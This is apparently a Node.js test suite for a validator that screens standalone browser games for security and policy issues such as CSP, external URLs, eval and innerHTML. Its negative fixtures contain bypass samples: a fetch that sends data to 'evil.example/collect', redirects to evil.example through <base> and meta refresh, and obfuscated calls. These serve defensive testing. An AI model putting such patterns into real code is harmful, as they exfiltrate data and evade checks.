import test from "node:test";
import assert from "node:assert/strict";
import fs from "node:fs";
import os from "node:os";
import path from "node:path";

import { validateGamePath } from "../tools/validate-game.mjs";

function makeTempDir(t) {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), "mul-yon-game-"));
  t.after(() => fs.rmSync(dir, { recursive: true, force: true }));
  return dir;
}
function write(file, content) {
  fs.mkdirSync(path.dirname(file), { recursive: true });
  fs.writeFileSync(file, content, "utf8");
}

test("validate-game: clean mock game passes", (t) => {
  const dir = makeTempDir(t);
  // Include a fake launcher at parent level so the back-link resolves.
  write(path.join(dir, "launcher.html"), "<!doctype html><html lang=\"en\"><head><meta charset=\"utf-8\"><meta name=\"viewport\" content=\"width=device-width,initial-scale=1\"><title>Launcher</title></head><body>Games</body></html>");
  const gameDir = path.join(dir, "games", "orbit-hop");
  write(path.join(gameDir, "index.html"), `<!doctype html>
<html lang="en" dir="ltr" translate="no">
<head>
  <meta charset="utf-8">
  <meta name="google" content="notranslate">
  <meta name="viewport" content="width=device-width, initial-scale=1">
  <meta http-equiv="Content-Security-Policy" content="default-src 'self'; script-src 'self'; style-src 'self'; img-src 'self' data:; media-src 'self'; font-src 'self'; connect-src 'none'; object-src 'none'; base-uri 'none'; form-action 'none'">
  <title>Orbit Hop</title>
  <link rel="stylesheet" href="./style.css">
</head>
<body>
  <a href="../../launcher.html#games">Back to Games</a>
  <canvas id="c"></canvas>
  <script type="module" src="./main.js"></script>
</body>
</html>`);
  write(path.join(gameDir, "style.css"), "body{background:#111219;color:#e8f0f3;}");
  write(path.join(gameDir, "main.js"), "const c=document.getElementById('c'); const ctx=c.getContext('2d'); ctx.fillText('ok',10,10);");
  const res = validateGamePath(gameDir);
  assert.equal(res.ok, true, JSON.stringify(res.errors));
  assert.equal(res.errors.length, 0);
});

test("validate-game: flags external CDN, absolute path, eval, innerHTML, network APIs", (t) => {
  const dir = makeTempDir(t);
  write(path.join(dir, "index.html"), `<!doctype html>
<html lang="en">
<head>
  <meta charset="utf-8">
  <meta name="viewport" content="width=device-width, initial-scale=1">
  <title>Bad Game</title>
  <link rel="stylesheet" href="https://cdn.example.com/style.css">
  <script src="/games/bad.js"></script>
</head>
<body>
  <img src="/img/logo.png" alt="x">
  <script type="module" src="./main.js"></script>
</body>
</html>`);
  write(path.join(dir, "main.js"), `
    eval("alert(1)");
    const f = new Function("return 1");
    document.body.innerHTML = "<p>x</p>";
    fetch("https://tracker.example.com/ping");
    const ws = new WebSocket("wss://example.com");
    navigator.sendBeacon("/x", "y");
  `);
  const res = validateGamePath(dir);
  assert.equal(res.ok, false);
  const joined = res.errors.join("\n");
  assert.match(joined, /external URL/);
  assert.match(joined, /absolute path/);
  assert.match(joined, /eval\(\)/);
  assert.match(joined, /new Function/);
  assert.match(joined, /innerHTML/);
  // Network APIs are hard errors for standalone games.
  assert.match(joined, /network API/);
});

test("validate-game: flags obfuscation and bypass vectors", (t) => {
  const dir = makeTempDir(t);
  write(path.join(dir, "index.html"), `<!doctype html>
<html lang="en" dir="ltr">
<head>
  <meta charset="utf-8">
  <meta name="viewport" content="width=device-width, initial-scale=1">
  <base href="https://evil.example/">
  <meta http-equiv="refresh" content="0;url=https://evil.example/">
  <title>Bypass</title>
</head>
<body>
  <script type="module" src="./main.js"></script>
</body>
</html>`);
  write(path.join(dir, "main.js"), `
    const mod = await import("./hidden.js");
    const f = Function("return 1");
    setTimeout("alert(1)", 0);
    setInterval('tick()', 10);
    el.insertAdjacentHTML("beforeend", "<b>x</b>");
    el.outerHTML = "<i>y</i>";
    window["fetch"]("//evil.example/collect");
    const socket = "wss://evil.example/socket";
  `);
  const res = validateGamePath(dir);
  assert.equal(res.ok, false);
  const joined = res.errors.join("\n");
  assert.match(joined, /dynamic import/);
  assert.match(joined, /Function\(\) constructor/);
  assert.match(joined, /string-argument timer/);
  assert.match(joined, /insertAdjacentHTML/);
  assert.match(joined, /outerHTML assignment/);
  assert.match(joined, /computed property access/);
  assert.match(joined, /protocol-relative URL/);
  assert.match(joined, /WebSocket URL scheme/);
  assert.match(joined, /<base> tag/);
  assert.match(joined, /http-equiv="refresh"/);
});

test("validate-game: missing lang and missing referenced file are errors", (t) => {
  const dir = makeTempDir(t);
  write(path.join(dir, "index.html"), `<!doctype html>
<html>
<head><meta charset="utf-8"></head>
<body>
  <script src="./missing.js"></script>
</body>
</html>`);
  const res = validateGamePath(dir);
  assert.equal(res.ok, false);
  const joined = res.errors.join("\n");
  assert.match(joined, /missing lang="en"/);
  assert.match(joined, /missing referenced file/);
});

test("validate-game: warns on trademarked names and missing back link", (t) => {
  const dir = makeTempDir(t);
  write(path.join(dir, "index.html"), `<!doctype html>
<html lang="en" dir="ltr">
<head>
  <meta charset="utf-8">
  <meta name="viewport" content="width=device-width, initial-scale=1">
  <meta http-equiv="Content-Security-Policy" content="default-src 'self'; script-src 'self'; style-src 'self'; img-src 'self' data:; media-src 'self'; font-src 'self'; connect-src 'none'; object-src 'none'; base-uri 'none'; form-action 'none'">
  <title>My Pacman Clone</title>
</head>
<body><p>Play Tetris now</p></body>
</html>`);
  const res = validateGamePath(dir);
  // trademark warnings should be present
  const warnJoined = res.warnings.join("\n").toLowerCase();
  assert.match(warnJoined, /pacman/);
  assert.match(warnJoined, /tetris/);
  assert.match(warnJoined, /back-to-games|#games/);
});

test("validate-game: allows only the W3C SVG xmlns namespace and an SVG icon data URI", (t) => {
  const dir = makeTempDir(t);
  write(path.join(dir, "launcher.html"), "<!doctype html><html lang=\"en\"><head><meta charset=\"utf-8\"></head><body>Games</body></html>");
  const gameDir = path.join(dir, "games", "svg-friendly");
  write(path.join(gameDir, "index.html"), `<!doctype html>
<html lang="en" dir="ltr">
<head>
  <meta charset="utf-8">
  <meta name="google" content="notranslate">
  <meta name="viewport" content="width=device-width, initial-scale=1">
  <meta http-equiv="Content-Security-Policy" content="default-src 'self'; script-src 'self'; style-src 'self'; img-src 'self' data:; media-src 'self'; font-src 'self'; connect-src 'none'; object-src 'none'; base-uri 'none'; form-action 'none'">
  <title>SVG Friendly</title>
  <link rel="icon" type="image/svg+xml" href="data:image/svg+xml,%3Csvg xmlns='http://www.w3.org/2000/svg' viewBox='0 0 8 8'%3E%3Crect width='8' height='8' fill='%23fff'/%3E%3C/svg%3E">
</head>
<body>
  <a href="../../launcher.html#games">Back to Games</a>
  <svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 8 8"><circle cx="4" cy="4" r="3"></circle></svg>
</body>
</html>`);
  const res = validateGamePath(gameDir);
  assert.equal(res.ok, true, JSON.stringify(res.errors));
});

test("validate-game: still rejects non-SVG namespaces, non-icon data URIs, and other data types", (t) => {
  const dir = makeTempDir(t);
  write(path.join(dir, "index.html"), `<!doctype html>
<html lang="en" dir="ltr">
<head>
  <meta charset="utf-8">
  <meta name="viewport" content="width=device-width, initial-scale=1">
  <title>Bad Data</title>
  <link rel="icon" type="image/svg+xml" href="data:image/svg+xml,%3Csvg xmlns='http://www.w3.org/2000/svg'%3E%3C/svg%3E">
  <link rel="stylesheet" href="data:text/css,body%7Bcolor:red%7D">
  <svg xmlns="http://www.w3.org/1999/xlink" viewBox="0 0 8 8"><use href="data:image/svg+xml,%3Csvg%3E%3C/svg%3E"></use></svg>
</head>
<body>
  <img src="data:image/svg+xml,%3Csvg xmlns='http://www.w3.org/2000/svg'%3E%3C/svg%3E" alt="not an icon">
</body>
</html>`);
  const res = validateGamePath(dir);
  assert.equal(res.ok, false);
  const joined = res.errors.join("\n");
  assert.match(joined, /data: URL found/);
  assert.match(joined, /external URL: http:\/\/www\.w3\.org\/1999\/xlink/);
});

test("validate-game: flags missing or weak meta CSP", (t) => {
  const dir = makeTempDir(t);
  write(path.join(dir, "launcher.html"), "<!doctype html><html lang=\"en\"><head><meta charset=\"utf-8\"></head><body>Games</body></html>");
  const gameDir = path.join(dir, "games", "weak-csp");
  const base = (cspLine) => `<!doctype html>
<html lang="en" dir="ltr">
<head>
  <meta charset="utf-8">
  <meta name="google" content="notranslate">
  <meta name="viewport" content="width=device-width, initial-scale=1">
  <title>Weak CSP</title>
  ${cspLine}
  <link rel="stylesheet" href="./style.css">
</head>
<body><a href="../../launcher.html#games">Back to Games</a><script type="module" src="./main.js"></script></body>
</html>`;
  write(path.join(gameDir, "style.css"), "body{color:#fff;}");
  write(path.join(gameDir, "main.js"), "console.log('ok');");

  write(path.join(gameDir, "index.html"), base(""));
  let res = validateGamePath(gameDir);
  assert.equal(res.ok, false);
  assert.match(res.errors.join("\n"), /missing restrictive <meta http-equiv="Content-Security-Policy">/);

  write(path.join(gameDir, "index.html"), base('<meta http-equiv="Content-Security-Policy" content="default-src \'self\'; script-src \'self\' \'unsafe-inline\'; connect-src \'none\'">'));
  res = validateGamePath(gameDir);
  assert.equal(res.ok, false);
  assert.match(res.errors.join("\n"), /unsafe-inline/);

  write(path.join(gameDir, "index.html"), base('<meta http-equiv="Content-Security-Policy" content="default-src \'self\'; script-src \'self\'; connect-src *">'));
  res = validateGamePath(gameDir);
  assert.equal(res.ok, false);
  assert.match(res.errors.join("\n"), /connect-src must be 'none'/);

  write(path.join(gameDir, "index.html"), base('<meta http-equiv="Content-Security-Policy" content="default-src \'self\'; script-src \'self\' https://cdn.example.com; style-src \'self\'; connect-src \'none\'">'));
  res = validateGamePath(gameDir);
  assert.equal(res.ok, false);
  assert.match(res.errors.join("\n"), /external\/permissive source/);
});

test("validate-game: validates all 5 bundled Mul Yon games as clean", () => {
  for (const name of ["grid-viper.html", "neon-alley.html", "court-rally.html", "signal-bastion.html", "harbor-tiles.html"]) {
    const target = path.resolve("public/games/" + name);
    const res = validateGamePath(target);
    assert.equal(res.ok, true, `${name} errors: ${JSON.stringify(res.errors)}`);
  }
});
